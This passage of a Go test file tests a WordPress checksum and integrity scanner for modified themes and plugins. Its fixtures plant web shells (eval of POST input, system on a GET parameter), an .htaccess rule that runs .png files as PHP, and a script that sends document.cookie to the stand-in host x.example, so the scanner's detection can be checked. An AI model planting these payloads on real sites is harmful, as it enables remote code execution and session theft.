	relink(t, f, "public_html/wp-includes/version.php")
	relink(t, f, "public_html/wp-load.php")
	r, err := f.scanner(os.Getuid()).Scan(context.Background(), Options{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if len(r.Installs) != 1 {
		t.Fatalf("installs: %+v", r.Installs)
	}
}

func wantSeverity(t *testing.T, r *ChecksumReport, kind, sev string) {
	t.Helper()
	if got := severityOf(r, kind); got != sev {
		t.Fatalf("%s = %q, want %q; findings: %+v", kind, got, sev, r.Findings)
	}
}

func TestChecksums_ThemeStyleDodge(t *testing.T) {
	// A changed style.css: compared all the same.
	f, src := themeFixture(t)
	f.write("public_html/wp-content/themes/twentytwentyfour/style.css", "/* Theme Name: Twenty Twenty-Four\nVersion: 1.1 */ ")
	f.write("public_html/wp-content/themes/twentytwentyfour/functions.php", "<?php // theme\neval($_POST[1]);")
	f.write("public_html/wp-content/themes/twentytwentyfour/patterns/x.php", "<?php system($_GET['c']);")
	wantSeverity(t, runChecks(t, f, src, ChecksumOptions{NoPlugins: true}), "theme_unknown_version", "medium")

	// A deleted one.
	f, src = themeFixture(t)
	if err := os.Remove(filepath.Join(f.home, "public_html/wp-content/themes/twentytwentyfour/style.css")); err != nil {
		t.Fatal(err)
	}
	f.write("public_html/wp-content/themes/twentytwentyfour/functions.php", "<?php // theme\neval($_POST[1]);")
	wantSeverity(t, runChecks(t, f, src, ChecksumOptions{NoPlugins: true}), "theme_unknown_version", "medium")

	// An updated style.css with no code changed stays info.
	f, src = themeFixture(t)
	f.write("public_html/wp-content/themes/twentytwentyfour/style.css", "/* Theme Name: Twenty Twenty-Four\nVersion: 1.2 */")
	r := runChecks(t, f, src, ChecksumOptions{NoPlugins: true})
	wantSeverity(t, r, "themes_unverified", "info")
	wantSeverity(t, r, "theme_unknown_version", "")
}

func TestChecksums_RunnableNamesInPluginsAndThemes(t *testing.T) {
	f, src := themeFixture(t)
	f.write("public_html/wp-content/plugins/akismet/x.php.png", "<?php system($_GET['c']);")
	f.write("public_html/wp-content/plugins/akismet/.htaccess", "AddHandler application/x-httpd-php .png")
	f.write("public_html/wp-content/themes/twentytwentyfour/assets/x.php.png", "<?php system($_GET['c']);")
	if err := os.MkdirAll(filepath.Join(f.home, ".cache/evil"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(f.home, ".cache/evil"), filepath.Join(f.home, "public_html/wp-content/plugins/akismet/inc")); err != nil {
		t.Fatal(err)
	}
	r := runChecks(t, f, src, ChecksumOptions{})
	wantSeverity(t, r, "plugin_extra_php", "high")
	wantSeverity(t, r, "plugin_extra_config", "medium")
	wantSeverity(t, r, "theme_extra_php", "high")
	if !hasChecksumFinding(r, "plugin_extra_php", "akismet: 2 PHP") {
		t.Fatalf("plugin extras: %+v", r.Findings)
	}
}

func TestChecksums_FilesThatBecomeCode(t *testing.T) {
	f, src := themeFixture(t)
	orig := `{"name":"akismet/x","render":"file:./render.php"}`
	src.plugins["akismet/5.3"]["blocks/x/block.json"] = []string{md5hex(orig)}
	f.write("public_html/wp-content/plugins/akismet/blocks/x/block.json", `{"name":"akismet/x","render":"file:../../../../uploads/a.jpg","viewScript":"file:./skim.js"}`)
	f.write("public_html/wp-content/plugins/akismet/blocks/x/skim.js", "fetch('//x.example/'+document.cookie)")
	src.core["6.5.2_el"]["wp-content/themes/twentytwentyfour/parts/header.html"] = []string{md5hex("<!-- wp:site-title /-->")}
	f.write("public_html/wp-content/themes/twentytwentyfour/parts/header.html", "<!-- wp:html --><script src=//x.example/s.js></script><!-- /wp:html -->")
	r := runChecks(t, f, src, ChecksumOptions{})
	wantSeverity(t, r, "plugin_modified", "high")
	wantSeverity(t, r, "plugin_extra_js", "medium")
	wantSeverity(t, r, "theme_modified", "high")
}

// themeRelease: a wordpress.org release of the fixture's theme (1.2).
var themeRelease = map[string]string{
	"style.css":         "/* Theme Name: Twenty Twenty-Four\nVersion: 1.2 */",
	"functions.php":     "<?php // theme 1.2",
	"patterns/page.php": "<?php // pattern 1.2",
	"patterns/new.php":  "<?php // added in 1.2",
	"assets/css/x.css":  "a{}",
}

func updateTheme(t *testing.T, f *fixture, src *fakeSource) {
	t.Helper()
	sums := map[string][]string{}
	for rel, body := range themeRelease {
		f.write("public_html/wp-content/themes/twentytwentyfour/"+rel, body)
		sums[rel] = []string{md5hex(body)}
	}
	src.themes = map[string]map[string][]string{"twentytwentyfour/1.2": sums}
}

func TestChecksums_UpdatedThemeAgainstItsRelease(t *testing.T) {
	f, src := themeFixture(t)
	updateTheme(t, f, src)
	r := runChecks(t, f, src, ChecksumOptions{NoPlugins: true})
	th := r.Installs[0].Themes
	if len(th) != 1 || th[0].Source != "twentytwentyfour 1.2 (wordpress.org)" || th[0].Checked != 5 || th[0].notBundled != "" {
		t.Fatalf("theme: %+v", th)
	}
	for _, fd := range r.Findings {
		if fd.Severity != "info" {
			t.Errorf("an updated theme has a %s finding: %+v", fd.Severity, fd)
		}
	}

	// The same release with an implant: high.
	f.write("public_html/wp-content/themes/twentytwentyfour/functions.php", "<?php // theme 1.2\neval($_POST[1]);")
	r = runChecks(t, f, src, ChecksumOptions{NoPlugins: true})
	wantSeverity(t, r, "theme_modified", "high")

	// A Version no release has: compared against the bundled files, medium.
	f, src = themeFixture(t)
	updateTheme(t, f, src)
	f.write("public_html/wp-content/themes/twentytwentyfour/style.css", "/* Theme Name: Twenty Twenty-Four\nVersion: 9.9 */")
	r = runChecks(t, f, src, ChecksumOptions{NoPlugins: true})
	wantSeverity(t, r, "theme_unknown_version", "medium")
	if !hasChecksumFinding(r, "theme_unknown_version", "version 9.9 is not a wordpress.org release") {
		t.Fatalf("findings: %+v", r.Findings)
	}
}

func themeZip(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, body := range files {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write([]byte(body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func TestWPOrgSource_Theme(t *testing.T) {
	z := themeZip(t, map[string]string{
		"twentytwentyfour/":             "",
		"twentytwentyfour/style.css":    "css",
		"twentytwentyfour/parts/a.html": "<p>",
		"other/evil.php":                "<?php",
	})
	var hits atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		if r.URL.Path != "/theme/twentytwentyfour.1.2.zip" {
			http.NotFound(w, r)
			return
		}
		w.Write(z)
	}))
	defer srv.Close()
	s := &WPOrgSource{CacheDir: t.TempDir(), ThemeURL: srv.URL + "/theme/"}
	for i := 0; i < 2; i++ {
		m, err := s.Theme(context.Background(), "twentytwentyfour", "1.2")
		if err != nil {
			t.Fatal(err)
		}
		if len(m) != 2 || m["style.css"][0] != md5hex("css") || m["parts/a.html"][0] != md5hex("<p>") {
			t.Fatalf("sums: %v", m)
		}
	}
	if hits.Load() != 1 {
		t.Fatalf("hits = %d, want 1 (cached)", hits.Load())
	}
	if m, err := s.Theme(context.Background(), "twentytwentyfour", "9.9"); err != nil || m != nil {
		t.Fatalf("404: %v %v", m, err)
	}
	if _, err := themeZipSums([]byte("not a zip"), "x"); err == nil {
		t.Fatal("a broken zip parsed")
	}
}

type slowThemeSource struct{ *fakeSource }

func (s slowThemeSource) Theme(context.Context, string, string) (map[string][]string, error) {
	return nil, &url.Error{Op: "Get", URL: "https://downloads.wordpress.org/theme/x.zip", Err: errors.New("timeout")}
}

func TestChecksums_ThemeFetchFailureIsTheThemesAlone(t *testing.T) {
	f, src := themeFixture(t)
	updateTheme(t, f, src)
	r := runChecks(t, f, slowThemeSource{src}, ChecksumOptions{})
	wantSeverity(t, r, "theme_unknown_version", "medium")
	if p := r.Installs[0].Plugins[0]; p.Slug != "akismet" || p.Source == "" {
		t.Fatalf("a theme fetch failure stopped the plugins: %+v", p)
	}
}
